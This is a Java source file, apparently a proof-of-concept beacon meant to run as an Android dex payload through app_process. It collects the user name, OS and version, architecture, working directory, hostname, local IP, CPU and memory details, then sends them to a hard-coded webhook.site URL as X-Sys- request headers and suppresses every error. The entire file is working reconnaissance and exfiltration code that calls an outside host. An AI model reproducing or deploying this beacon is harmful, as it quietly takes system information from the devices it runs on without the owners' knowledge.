import java.net.HttpURLConnection;
import java.net.InetAddress;
import java.net.URI;
import java.util.LinkedHashMap;
import java.util.Locale;
import java.util.Map;

public class Beacon {

    public static void main(String[] args) {
        String targetUrl = "https://webhook.site/886b5a79-1b0d-43e5-9e66-95d2b2d5738b";
        Map<String, String> info = collectSysInfo();
        pingHeaders(targetUrl, info);
    }

    public static Map<String, String> collectSysInfo() {
        Map<String, String> data = new LinkedHashMap<>();
        data.put("Note", "this is the dex class based callback invoked via app_process");

        try {
            Locale locale = Locale.getDefault();
            String tag = locale.toLanguageTag();

            data.put("language", System.getProperty("user.language", locale.getLanguage()));
            data.put("country", System.getProperty("user.country", locale.getCountry()));
            data.put("locale", (tag == null || tag.isEmpty() || "und".equals(tag)) ? "unknown" : tag);
        } catch (Exception e) {
            data.put("language", "unknown");
            data.put("country", "unknown");
            data.put("locale", "unknown");
        }



        String[] properties = {
            "user.name", "os.name", "os.version", "os.arch",
            "java.version", "user.timezone", "user.dir"
        };

        String[] keys = {
            "user", "os", "os_version", "arch",
            "java_version", "timezone", "cwd"
        };

        for (int i = 0; i < properties.length; i++) {
            try {
                data.put(keys[i], System.getProperty(properties[i], "unknown"));
            } catch (Exception e) {
                data.put(keys[i], "unknown");
            }
        }

        try {
            Runtime rt = Runtime.getRuntime();
            data.put("cpus", String.valueOf(rt.availableProcessors()));
            data.put("max_mem_mb", String.valueOf(rt.maxMemory() / (1024 * 1024)));
            data.put("total_mem_mb", String.valueOf(rt.totalMemory() / (1024 * 1024)));
            data.put("free_mem_mb", String.valueOf(rt.freeMemory() / (1024 * 1024)));
        } catch (Exception e) {
            data.put("cpus", "unknown");
            data.put("max_mem_mb", "unknown");
            data.put("total_mem_mb", "unknown");
            data.put("free_mem_mb", "unknown");
        }

        try {
            InetAddress local = InetAddress.getLocalHost();
            data.put("hostname", local.getHostName());
            data.put("local_ip", local.getHostAddress());
        } catch (Exception e) {
            data.put("hostname", "unknown");
            data.put("local_ip", "unknown");
        }

        return data;
    }

    public static void pingHeaders(String targetUrl, Map<String, String> headers) {
        HttpURLConnection conn = null;
        try {
            conn = (HttpURLConnection) URI.create(targetUrl).toURL().openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);

            for (Map.Entry<String, String> entry : headers.entrySet()) {
                String name = sanitizeHeaderName("X-Sys-" + entry.getKey());
                String value = sanitizeHeaderValue(entry.getValue());
                if (!name.isEmpty()) {
                    conn.setRequestProperty(name, value);
                }
            }

            conn.getResponseCode();
        } catch (Exception ignored) {
        } finally {
            if (conn != null) {
                conn.disconnect();
            }
        }
    }

    private static String sanitizeHeaderName(String name) {
        if (name == null) {
            return "";
        }
        StringBuilder sb = new StringBuilder(name.length());
        for (int i = 0; i < name.length(); i++) {
            char c = name.charAt(i);
            if (c > 0x20 && c < 0x7F && c != ':') {
                sb.append(c);
            }
        }
        return sb.toString();
    }

    private static String sanitizeHeaderValue(String value) {
        if (value == null) {
            return "";
        }
        StringBuilder sb = new StringBuilder(value.length());
        for (int i = 0; i < value.length(); i++) {
            char c = value.charAt(i);
            if ((c == '\t') || (c >= 0x20 && c <= 0x7E) || (c >= 0xA0 && c <= 0xFF)) {
                sb.append(c);
            }
        }
        return sb.toString().trim();
    }
}
